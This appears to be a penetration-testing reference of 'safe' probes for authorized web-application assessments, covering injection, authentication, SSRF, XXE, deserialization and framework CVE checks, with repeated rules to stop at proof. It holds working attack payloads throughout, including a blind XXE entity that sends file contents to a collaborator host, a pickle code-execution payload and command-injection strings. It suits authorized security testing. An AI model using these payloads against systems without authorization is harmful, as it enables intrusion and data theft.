# Safe Test Payloads & Probes

Minimal, non-destructive probes. Every payload here is chosen to **prove a condition**, not to exploit it. Escalate only as far as needed for evidence, then stop.

**Universal rules**
- Use obviously-synthetic markers so defenders can identify your traffic: `poc_vapt_<epoch>`, `example.test` domains, `PocPass123!`.
- Never run destructive SQL (`DROP`, `DELETE`, `UPDATE`), destructive shell (`rm`, `shutdown`), or unbounded loops.
- Never brute-force beyond a handful of attempts on production.
- Always run a **benign control** alongside the payload.
- Record the full request/response pair for both.

---

## Authentication probes

```
# Missing auth — run against EVERY endpoint from Phase 03
curl -sik -X POST https://host/api/endpoint -H 'Content-Type: application/json' -d '{}'
# no Authorization header, no cookies. Anything other than 401/403 is a candidate.

# Enumeration signal (needs ≥2 known-existing and ≥2 known-nonexistent identities)
{"email":"known.real@example.com"}   vs  {"email":"definitely_not_a_user_9f3a@example.test"}
# compare: status, body, redirect, and response time (10 samples each, use medians)

# Password policy
{"password":""}  {"password":"a"}  {"password":"12345678"}  {"password":"<username>"}

# Auth-flag tampering (send alongside legitimate fields)
"isAdmin":true   "role":"admin"   "is_verified":true   "authenticated":true
"userId":<other>  "user_id":<other>  "account_id":<other>  "tenant_id":<other>

# Social-login token validation — the high-yield test
{"token":"not_a_real_provider_token","email":"poc_test@example.test"}
# A valid session in response = provider assertion is not being validated.

# HTTP method bypass
for m in GET POST PUT PATCH DELETE HEAD OPTIONS TRACE; do curl -sik -X $m https://host/admin/x; done

# Path/normalisation bypass
/admin  /Admin  /ADMIN  /admin/  /admin/.  /admin/..;/  /%61dmin  /app/../admin  //admin  /admin%20  /admin;x=1

# Header-based bypass
X-Original-URL: /admin        X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1    X-Forwarded-Host: evil.example.test
X-Custom-IP-Authorization: 127.0.0.1
```

## JWT probes

```
# alg:none          → header {"alg":"none","typ":"JWT"}, signature removed
# alg confusion     → RS256 token re-signed HS256 using the public key as the secret
# signature check   → flip ONE base64 character in the signature; expect 401 on every protected route
# claim tampering   → change "role":"user" → "admin", "tenant_id", "sub", "exp" (re-sign only if you hold the key)
# expiry            → decode exp - iat to get the lifetime; >1h with no revocation is reportable
# kid injection     → "kid":"../../dev/null", "kid":"' UNION SELECT 'x"
# revocation        → capture token → logout / change password → replay the SAME token
```

Decode locally; never send tokens to an online decoder.

## Authorization / IDOR probes

```
# Identifier substitution — try every location
/api/users/1001  →  /api/users/1002
?userId=1001     →  ?userId=1002
{"userId":1001}  →  {"userId":1002}
Cookie: uid=1001 →  uid=1002
JWT claim sub/tenant_id
GraphQL variable
Base64/hashid-encoded IDs — decode, increment, re-encode
UUIDs — try IDs harvested from other responses rather than guessing

# Required replay matrix (change ONLY identity, keep everything else identical)
Owner token   → baseline (should succeed)
Other user    → should 403
No token      → should 401
Lower role    → should 403
Other tenant  → should 403/404

# Write-side (frequently weaker than read-side)
PUT/PATCH/DELETE on another principal's object
Nested resources: /orders/{myOrder}/items/{otherUsersItem}
Bulk/aggregate: /api/report?userIds=1,2,3  /api/export  /api/search?all=true

# Mass assignment (send extras, then RE-READ the object to confirm persistence)
"role":"admin"  "isAdmin":true  "verified":true  "balance":999999
"tenant_id":<other>  "owner_id":<other>  "status":"approved"  "createdBy":<other>
```

## SQL injection probes

```
# Boolean differential (needs all three)
'                          → error / different behaviour?
' AND '1'='1               → same as baseline?
' AND '1'='2               → different from baseline?

# Numeric
1  vs  1 AND 1=1  vs  1 AND 1=2

# Time-based (alternate control/payload ≥3 each; confirm the delay TRACKS your value)
' AND SLEEP(5)-- -         then  ' AND SLEEP(2)-- -
'; WAITFOR DELAY '0:0:5'--
' AND (SELECT pg_sleep(5))-- -

# Proof value only — do not enumerate schemas
' UNION SELECT 1,2,3-- -    (column count only)
version()  @@version  current_user
```

Stop at proof of injection. Do not extract table names, dump rows, or read files.

## NoSQL injection probes

```json
{"email":{"$ne":null},"password":{"$ne":null}}
{"email":{"$gt":""}}
{"email":{"$regex":"^a"}}
{"email":{"$exists":true}}
{"$where":"1==1"}
```
Prove a **behavioural change** (auth bypass, altered result set), not merely a different error message.

## XSS probes — determine context first

```
# Detection marker (harmless, unique, greppable)
poc7vapt7xss

# Context breaks
HTML body      : <poc>x</poc>            → does it render as an element?
Attribute      : " autofocus onfocus=1 x="
JS string      : ';x=1;//     and    \';x=1;//
JS block       : </script><poc>
URL/href       : javascript:1
CSS            : expression(1)  / --x:1

# Execution proof (choose the least intrusive that works)
<img src=x onerror=console.log('poc7vapt7xss')>
<svg onload=document.title='poc7vapt7xss'>
```

Before claiming XSS, record: `Content-Type`, `X-Content-Type-Options`, CSP header, encoding applied, and the **observed execution**. Reflection alone is not XSS.

## SSTI probes

```
{{7*7}}   ${7*7}   <%= 7*7 %>   #{7*7}   {{7*'7'}}   ${{7*7}}   @(7*7)
```
`49` (or `7777777`) in the response confirms evaluation. Identify the engine, then stop — do not proceed to RCE.

## Command injection probes

```
;echo poc7vapt      |echo poc7vapt      `echo poc7vapt`      $(echo poc7vapt)
&& echo poc7vapt    %0aecho poc7vapt
# blind: ;sleep 5   (with a control run, ≥3 samples each)
```
Never spawn shells, never fetch remote payloads.

## SSRF probes

```
# Reachability proof — prefer a collaborator you control
http://<your-collaborator>/poc7vapt

# Localhost / internal (bounded; confirm reachability, then stop)
http://127.0.0.1/   http://localhost:8080/   http://[::1]/   http://0.0.0.0/

# Bypass forms
http://127.1/   http://2130706433/   http://0177.0.0.1/
http://localtest.me/   http://evil.test#@127.0.0.1/   http://127.0.0.1%00.example.test/

# Protocol probes
file:///etc/hostname   gopher://   dict://
```
**Do not** retrieve cloud-metadata credentials. Demonstrate that metadata endpoints are reachable, then stop and describe the impact.

## Path traversal / LFI probes

```
../../../../etc/hostname
....//....//etc/hostname
..%2f..%2fetc%2fhostname
%252e%252e%252fetc%252fhostname
/etc/hostname%00.png
..\..\..\windows\win.ini
```
One harmless canonical file is sufficient proof.

## XXE probes

**Step 1 — Internal entity (parser detection):**
```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY poc "poc7vapt">]>
<r>&poc;</r>
<!-- If "poc7vapt" appears in response → entity expansion confirmed, parser is vulnerable -->
```

**Step 2 — External entity (file read, in-band):**
```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<r>&xxe;</r>
<!-- One harmless canonical file is sufficient proof. -->
```

**Step 3 — OOB/blind XXE (when no response reflection):**
```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % xxe SYSTEM "http://COLLABORATOR/xxe-probe">
  %xxe;
]>
<r>test</r>
<!-- Check collaborator for DNS/HTTP hit. Replace COLLABORATOR with your controlled server. -->
```

**Step 4 — Parameter entity (bypasses some parsers that block general entities):**
```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % data SYSTEM "file:///etc/hostname">
  <!ENTITY % param "<!ENTITY exfil SYSTEM 'http://COLLABORATOR/?d=%data;'>">
  %param;
]>
<r>&exfil;</r>
```

**Step 5 — File-format variants (same probes, different containers):**
- **SVG:** Wrap in `<svg xmlns="http://www.w3.org/2000/svg">` with DOCTYPE above
- **DOCX/OOXML:** Inject into `[Content_Types].xml` or `word/document.xml` inside the ZIP
- **XLSX:** Inject into `xl/sharedStrings.xml` inside the ZIP
- **SOAP:** Inject DOCTYPE before the SOAP envelope
- **SAML:** Inject into assertion or metadata XML

**Safety:** Never send billion-laughs or any expansion bomb. One harmless file read is
sufficient proof. Stop at `/etc/hostname` or a Windows equivalent (`C:\Windows\win.ini`).

## Open redirect probes

```
?next=https://example.test/poc      ?url=//example.test
?redirect=/\example.test            ?returnUrl=https:/\example.test
?to=https://legit.com@example.test
```
Confirm the final `Location` points to a fully attacker-controlled external origin.

## CORS probes

```bash
curl -sik https://host/api/sensitive -H 'Origin: https://evil.example.test'
curl -sik https://host/api/sensitive -H 'Origin: null'
curl -sik https://host/api/sensitive -H 'Origin: https://host.evil.example.test'
curl -sik https://host/api/sensitive -H 'Origin: https://hostevil.test'
```
A finding requires: reflected/permissive `Access-Control-Allow-Origin` **+** `Access-Control-Allow-Credentials: true` **+** the endpoint returning sensitive data.

## Rate limiting probes

```bash
# Bounded burst — 15 requests, then stop
for i in $(seq 1 15); do
  curl -so /dev/null -w "%{http_code} " -X POST https://host/api/login \
    -H 'Content-Type: application/json' \
    -d "{\"email\":\"poc_$i@example.test\",\"password\":\"x\"}"
done; echo
```
Also test: does `X-Forwarded-For` rotation reset the counter? Is the limit per-IP or per-account? Is it at the edge or in-app (try the origin directly)?

## Race condition probes

```bash
# Small parallel burst against a single-use resource — 8 requests, once
for i in $(seq 1 8); do
  curl -s -X POST https://host/api/redeem -H "Authorization: Bearer $T" \
    -H 'Content-Type: application/json' -d '{"code":"POCCODE"}' &
done; wait
```
Then re-read state to see whether the resource was consumed more than once. Do not scale this up.

## HTTP request smuggling
Detect only via timing/differential behaviour with **bounded** probes, and only where explicitly authorized — desync affects other users' traffic. Default: **do not test on production**; record as `Not Tested — risk to other users` unless the user explicitly authorizes it.

## GraphQL probes

```graphql
# introspection
{__schema{types{name fields{name}}}}
# field suggestion leak (when introspection is off)
{user{emial}}
# depth
{a{b{a{b{a{b{a{b{__typename}}}}}}}}}
# aliasing / batching (rate-limit & OTP brute-force vector)
{a:verify(code:"111111"){ok} b:verify(code:"111112"){ok}}
```

## File upload probes

```
poc.php.jpg   poc.jpg.php   poc.pHp   poc.php%00.jpg   poc.php;.jpg
poc.svg  →  <svg xmlns="http://www.w3.org/2000/svg" onload="console.log('poc7vapt')"/>
poc.html →  <script>console.log('poc7vapt')</script>
../../poc.txt  (filename traversal)
Content-Type: image/png  with a non-image body
Valid PNG magic bytes + appended script payload
.htaccess / web.config  (handler override)
```
After upload: locate the stored URL, check whether it executes, whether it is publicly reachable, and whether the name is predictable.

## JSON / schema robustness probes

```json
{"field":null}  {"field":[]}  {"field":{}}  {"field":123}  {"field":"123"}
{"field":" "}          // NUL byte — classic 500 / stack-trace trigger
{"a":{"a":{"a":{ /* 50 deep */ }}}}
{"__proto__":{"polluted":true}}      // prototype pollution
{"constructor":{"prototype":{"x":1}}}
duplicate keys: {"role":"user","role":"admin"}
HPP: ?id=1&id=2   ?id[]=1&id[]=2
```

---

## DATA-FORMAT & MODEL-FILE PROOFS

For the **Data-format & model-file upload** branch. These are generators, not payloads to
paste — build the artifact, upload it, and read the result back through whatever preview,
schema or stats view the product offers. All three are non-destructive.

**HDF5 external link → server-side arbitrary file read.** The read happens when the server
opens the file. Point it at something unambiguously server-side but not sensitive:

```python
# make_poc.py — requires h5py
import h5py
with h5py.File("poc_extlink.h5", "w") as f:
    f["poc_marker"] = [1, 2, 3]                          # benign control dataset
    f["poc_read"] = h5py.ExternalLink("/etc/hostname", "/")
# Upload poc_extlink.h5. If the preview/schema panel renders content of /etc/hostname,
# that IS the finding. Stop. Do not repoint at credentials.
```

**Pickle / `torch.load` code execution — out-of-band proof only.** Never a shell, never a
destructive call. A DNS lookup proves execution and touches nothing:

```python
# poc_pickle.py — the payload runs on the SERVER when it deserializes
import pickle, socket
class POC:
    def __reduce__(self):
        # DNS-only. Resolves your Collaborator host; no shell, no write, no egress payload.
        return (socket.gethostbyname, ("poc-<epoch>.<your-collaborator-host>",))
open("poc.pkl", "wb").write(pickle.dumps(POC()))
```
An interaction on your listener is complete proof of remote code execution. Record the
Collaborator hit and the upload request in `evidence/`; do not escalate further.

### Per-runtime deserialization probes — safe detection only

The Pickle probe above covers Python. Below are the equivalent safe-detection probes for every
other common runtime. The rule is the same everywhere: **prove the deserialization surface
exists, never escalate to code execution.** DNS-only or reflection-based proof. Never use
RCE gadget chains (CommonsCollections, ObjectDataProvider, Gem::Installer, POP chains, etc.).

**General detection — check first on every target:**
Any binary/opaque blob in cookies, headers or parameters → decode and check magic bytes.
A `Content-Type` mismatch (receiving binary when JSON is expected) → serialization probe
candidate. Stack traces mentioning `deserialize`, `unmarshal`, `unserialize`, `pickle.loads`,
`Marshal.load` or `ObjectInputStream` → confirmed deserialization surface.

**Java deserialization:**

| Signal | What to look for |
|--------|------------------|
| Magic bytes | `rO0AB` (base64) or `ac ed 00 05` (hex) in any parameter, cookie or header |
| Content-Type | `application/x-java-serialized-object` |
| Stack traces | `ObjectInputStream`, `readObject`, `readResolve` in error output |
| JSF ViewState | `javax.faces.ViewState` parameter — decode; check whether encrypted/MAC'd |
| Common locations | Custom session handling, RMI endpoints, JMX, message queues, JBoss/WebLogic/Tomcat admin channels |

Safe probe — DNS-only ysoserial URLDNS gadget:
```
java -jar ysoserial.jar URLDNS http://poc-<epoch>.<collaborator> | base64 -w0
```
Inject the base64 output where the magic bytes were found. A DNS interaction on the
collaborator is complete proof. **Never use CommonsCollections, BeanShell or any command-
execution gadget.** URLDNS resolves a hostname and nothing else.

**\.NET deserialization:**

| Signal | What to look for |
|--------|------------------|
| ViewState | `__VIEWSTATE` parameter (base64). `__VIEWSTATEGENERATOR` present = MAC enabled |
| BinaryFormatter | `AAEAAAD/////` base64 prefix in any parameter |
| JSON.NET TypeNameHandling | `$type` property accepted in JSON input |
| DataContractSerializer | `xmlns:` prefixed XML in request bodies |
| Tells | `X-AspNet-Version` header, `.aspx` handler, detailed .NET stack traces |

Safe probes:
```
# TypeNameHandling detection — error-based
{"$type":"System.Diagnostics.Process"}
# → error referencing System.Diagnostics confirms TypeNameHandling is AUTO or higher

# DNS-only proof via System.Uri
{"$type":"System.Uri","AbsoluteUri":"http://poc-<epoch>.<collaborator>"}
# → DNS interaction confirms deserialization with type resolution
```
**Never use ObjectDataProvider, TypeConfuseDelegate or other RCE gadgets.**

**PHP deserialization:**

| Signal | What to look for |
|--------|------------------|
| unserialize() | `O:4:"User":2:{s:` patterns in parameters or cookies |
| phar:// | File operations that accept user-controlled paths |
| Tells | `unserialize(): Error` or `Allowed memory size` in error output |
| Common locations | Session handlers, cached objects, file metadata, shopping carts |

Safe probes:
```
# Harmless stdClass instantiation — confirms unserialize() is called
O:8:"stdClass":0:{}

# phar:// — requires a pre-crafted PHAR polyglot (JPEG header + PHAR manifest)
# If file operations process phar://upload/image.jpg, metadata is deserialized
phar://upload/poc.jpg/test
```
**Never chain POP gadgets for code execution. Object instantiation proof only.**

**Ruby Marshal:**

| Signal | What to look for |
|--------|------------------|
| Magic bytes | `\x04\x08` hex prefix in cookies or parameters (Marshal.dump output) |
| Rails sessions | `_session_id` cookie containing serialized objects (pre-Rails 4) |
| Common locations | Session cookies, cached objects, message queues, Sidekiq/Resque payloads |

Safe probe: `Marshal.dump("test")` → base64 → inject where the magic bytes were found.
If the value is reflected or parsed without error, Marshal.load is confirmed.
**Never use Gem::Installer, ERB or similar RCE gadgets.**

**Python YAML (yaml.load vs yaml.safe\_load):**

| Signal | What to look for |
|--------|------------------|
| Content-Type | `application/x-yaml`, `text/yaml`, `text/x-yaml` |
| Tells | `yaml.scanner.ScannerError` or `yaml.parser.ParserError` in error responses |
| Common locations | Config upload endpoints, CI/CD definitions, template engines |

Safe probe:
```yaml
# Type tag detection — parsed as boolean True only by yaml.load(), not safe_load()
!!python/name:builtins.True
```
If the server treats it as boolean `True` (not as the literal string), `yaml.load()` is used
with the full Loader. **Never send `!!python/object/apply:os.system` or any execution tag.**

---

**Decompression bombs / OOM (Parquet, zip, HDF5 chunking):** **describe, do not detonate.**
Report the missing size/ratio/row limit from the parser's observed behaviour on a small,
legitimate file plus the absence of a documented cap — never by actually exhausting the host.

---

## AUDIT-TRAIL INTEGRITY PROBES

For `owasp-coverage.md#a09-integrity`. Place these in any field that plausibly reaches a log
(username, User-Agent, Referer, filename, search term), then look for them in a log viewer,
admin panel, audit UI, SIEM export or verbose error.

```
CRLF-forged entry:   poc_user%0d%0a2026-01-01T00:00:00Z INFO poc-probe forged-entry-marker
Newline literal:     poc_user\n[AUDIT] action=login result=success actor=administrator
ANSI/terminal:       poc_user\x1b[2K\x1b[1A          (log-viewer rendering abuse)
JSON-log breakout:   poc_user","level":"info","actor":"administrator","poc":"
Syslog priority:     <34>poc-probe-marker
Attribution swap:    add actor / user_id / on_behalf_of / X-Forwarded-For to a request
                     that already authenticates you, and see which one the record believes
Timestamp control:   send created_at / timestamp / occurred_at in the body and check the record
```

**Prove the write, not the consequence.** Your forged line appearing in the audit view is the
finding. Do not then delete or alter real entries to demonstrate that you could.

---

## EXTENDED HTTP VERBS

For the Phase 03 write-primitive sweep. Every created object is named `poc-probe-<epoch>` and
is `DELETE`d in the same session, with both requests captured.

```
PROPFIND  → 207 multistatus = WebDAV live; the body enumerates the tree
MKCOL     → 201 = you can create directories. Arbitrary namespace write.
PUT       → 201/204 = you can create files. Where do they land? Are they served back?
COPY / MOVE (with Destination: header) → you can relocate another principal's object
LOCK      → 200 = you can deny others access to a path (DoS-adjacent — note it, do not hold it)
TRACE     → 200 = default config marker
```

```bash
curl -sS -X MKCOL "$BASE/poc-probe-$(date +%s)/" -D evidence/verb-mkcol.txt
curl -sS -X DELETE "$BASE/poc-probe-<same-epoch>/" -D evidence/verb-cleanup.txt   # always
```

---

## CLASSES THIS FILE PREVIOUSLY DID NOT NAME

Measured against the PayloadsAllTheThings index (63 attack classes), the skill covered 55.
These are the eight it never mentioned. Each is here because a tester who has never heard the
name will not think to look for it — not because each applies to every target.

```
# XS-Leak  (cross-origin inference; no response body needed)
#   Tell: any authenticated response whose SIZE, TIMING, STATUS or frame count differs
#         by user state. Search endpoints are the classic carrier.
#   Probe: from an attacker origin, embed the target and measure a side channel:
#     <img src=".../search?q=secret" onload=A onerror=B>     # status oracle
#     performance.getEntriesByName(url)                       # timing / cache oracle
#     frame count after window.open()                         # navigation oracle
#   Report only with a working differential across two known states. This is a real
#   class, not theory - but it is easy to over-claim, so bound it hard.

# XSLT Injection  (server-side XML transformation)
#   Tell: the app renders XML through XSLT - report/export builders, SOAP, RSS, SVG pipelines.
#   Probe (read-only, version disclosure first):
#     <xsl:value-of select="system-property('xsl:version')"/>
#     <xsl:value-of select="system-property('xsl:vendor')"/>
#   Escalation exists (document(), EXSLT extensions -> file read / RCE). Establish
#   version + vendor, prove injection, and STOP. Do not run extension functions.

# ORM Leak  (filter/lookup abuse in Django, Prisma, Sequelize, TypeORM, Rails)
#   Tell: a query parameter that maps onto an ORM filter - ?name__startswith=, ?filter[..],
#         ?where=, ?orderBy=, ?include=, ?select=
#   Probe: walk a relation the UI never exposes, or filter on a hidden column:
#     ?user__password__startswith=a      # blind char-by-char on a hashed field
#     ?include=user.passwordHash          # Prisma over-fetch
#     ?orderBy=user.email                 # ordering oracle on a field you cannot read
#   The finding is reading a field or relation the API never intended to expose.

# LaTeX Injection  (PDF/report generation)
#   Tell: "download as PDF", invoices, certificates, generated reports.
#   Probe (benign, no shell):  \input{/etc/hostname}   or   \lstinputlisting{/etc/hostname}
#   Content of a harmless server-side file appearing in the PDF IS the finding.
#   Never use \write18 / --shell-escape - that is command execution, not a proof.

# External Variable Modification  (legacy PHP)
#   Tell: PHP, older codebase, parameters that map to bare variable names.
#   Probe: send a parameter that collides with an internal variable and see if it wins:
#     ?is_admin=1  ?authenticated=1  ?_SESSION[role]=admin
#   Root causes: extract($_REQUEST), register_globals, import_request_variables().

# XPATH Injection is covered above; XSLT and XPATH are different engines - do not conflate.

# Java RMI / thick-client RPC
#   Tell: ports 1099, 1098, 4444, 8083, or a Java client alongside the web app.
#   Scope note: usually OUTSIDE a web-application engagement. Record it as discovered
#   attack surface and ask before touching it.

# Google Web Toolkit (GWT)
#   Tell: /*.nocache.js, *.cache.html, *.gwt.rpc, request bodies like 7|0|6|http://...
#   Probe: fetch the .gwt.rpc policy file - it enumerates every serialisable type and
#   service method, which is a free API inventory. Then replay RPC calls with altered
#   type/parameter fields.

# Headless-browser surface  (this is a TOOL class in PATT, not a bug class)
#   Two uses: (1) solving a JS interstitial to reach the origin during authorized
#   testing, (2) the target itself running a headless browser server-side - screenshot,
#   PDF, link-preview and scraper features. (2) is an SSRF and local-file-read surface:
#   feed it file:// , http://169.254.169.254/ and a collaborator URL.
```

**External index.** `https://github.com/swisskyrepo/PayloadsAllTheThings` is the reference
corpus for payload syntax across all 63 classes. Use it to look up *how to phrase* a payload
for a class you have already decided to test.

Three rules when using it, because the corpus is a payload dump and this skill is not:
1. **Every payload there is offensive by default.** This file's payloads are chosen to be
   minimal and non-destructive; theirs are chosen to work. Reduce before sending.
2. **A payload firing is not a finding.** It still passes the Phase 13 gate — reproduction,
   negative control, trust boundary, bounded impact — like anything else.
3. **Class coverage is not a checklist to fire at every target.** Select by discovered
   surface (`methodology.md#adaptive-branches`), not by working down the list.

---

## Component-CVE Verification Probes

The probes below fingerprint AND verify known vulnerability patterns per framework. They are
arranged by technology, not by bug class, so they complement the class-based probes above.
Use them after Phase 04 fingerprinting identifies the stack — they are the "what to send"
counterpart to `methodology.md#component-cve-pipeline`'s "how to think about it".

### Common Framework CVE Patterns

**Spring Boot / Spring Framework:**
- Spring4Shell (CVE-2022-22965): `class.module.classLoader.URLs%5B0%5D=0` — detect via 400 vs 200
- Actuator exposure: `/actuator`, `/actuator/env`, `/actuator/heapdump`, `/actuator/mappings`
- SpEL injection: `${7*7}` in parameters that reach SpEL evaluator
- Spring Cloud Gateway RCE patterns: `POST /actuator/gateway/routes`

**Apache Struts:**
- OGNL injection (CVE-2017-5638 pattern): `Content-Type: %{#context...}` — DNS-only
- Namespace redirect (CVE-2018-11776): action name with OGNL `${...}`
- DevMode check: `?debug=console`

**WordPress:**
- Version: `/readme.html`, `/wp-includes/version.php` hash, `<meta name="generator">`
- Plugin enum: `/wp-content/plugins/<name>/readme.txt` for top 50 vulnerable plugins
- XML-RPC: `POST /xmlrpc.php` with `system.listMethods` — brute-force, SSRF, pingback
- REST API user enum: `/wp-json/wp/v2/users`

**Apache HTTP Server:**
- Path traversal (CVE-2021-41773/42013): `GET /cgi-bin/.%2e/%2e%2e/etc/passwd`
- mod_proxy SSRF (CVE-2021-40438): `GET /?unix:AAAAAA....|http://internal/`

**Nginx:**
- Off-by-slash alias traversal: `/assets../etc/passwd` when `alias /var/www/assets/`
- Merge_slashes (CVE-2019-20372): request smuggling via chunked encoding

**Node.js / Express:**
- Prototype pollution: `{"__proto__": {"isAdmin": true}}` in JSON body
- Path traversal in static middleware: `GET /static/../../../etc/passwd`
- Template injection: `#{7*7}` (Pug), `{{7*7}}` (Handlebars/Mustache/EJS)

**Laravel / PHP:**
- Debug mode: `/_ignition/health-check`, Telescope `/telescope`
- ENV exposure: `/.env`, `/storage/logs/laravel.log`
- Deserialization: `APP_KEY` in `.env` → encrypted session cookie → RCE
- PHPInfo: `phpinfo()` pages with full config

**Django:**
- Debug mode: trigger 404 → URL pattern disclosure, trigger 500 → stack trace + settings
- Admin exposure: `/admin/` with default login
- Secret key in error: `settings.SECRET_KEY` in debug traceback

**Ruby on Rails:**
- Console exposure: `/rails/console` (Puma/WEBrick debug)
- Info routes: `/rails/info/routes`, `/rails/info/properties`
- Active Storage traversal: `/rails/active_storage/blobs/`

### Version-Agnostic CVE Detection Endpoints

These endpoints indicate vulnerable configurations regardless of exact version:

| Endpoint Pattern | Indicates | Risk |
|-----------------|-----------|------|
| `/server-status` | Apache mod_status enabled | Information Disclosure |
| `/server-info` | Apache mod_info enabled | Information Disclosure |
| `/.git/HEAD` | Git repository exposed | Source Code Disclosure |
| `/.svn/entries` | SVN repository exposed | Source Code Disclosure |
| `/.DS_Store` | macOS metadata exposed | File Listing |
| `/elmah.axd` | .NET error log viewer | Information Disclosure |
| `/trace.axd` | .NET trace viewer | Information Disclosure |
| `/phpinfo.php` | PHP configuration exposed | Information Disclosure |
| `/wp-config.php.bak` | WordPress config backup | Credential Disclosure |
| `/.env` | Environment file exposed | Credential Disclosure |
| `/actuator/env` | Spring environment exposed | Credential Disclosure |
| `/debug/pprof` | Go profiler exposed | Information Disclosure |
| `/graphiql` | GraphQL IDE exposed | API Discovery |
| `/swagger-ui.html` | API docs exposed | API Discovery |
| `/_cat/indices` | Elasticsearch exposed | Data Access |
| `/solr/admin` | Solr admin exposed | Data Access |

---

## SELF-CHECK BEFORE SENDING ANY PAYLOAD

1. Can this destroy, delete, or corrupt data? → **do not send**
2. Can this degrade service for real users? → **do not send**
3. Does this touch a real user's account? → use a test account, or get explicit approval
4. Is this the minimum request that proves the condition? → if not, reduce it
5. Do I have a benign control to compare against? → if not, add one
6. Will the evidence be reproducible by the client's engineer? → if not, capture more context
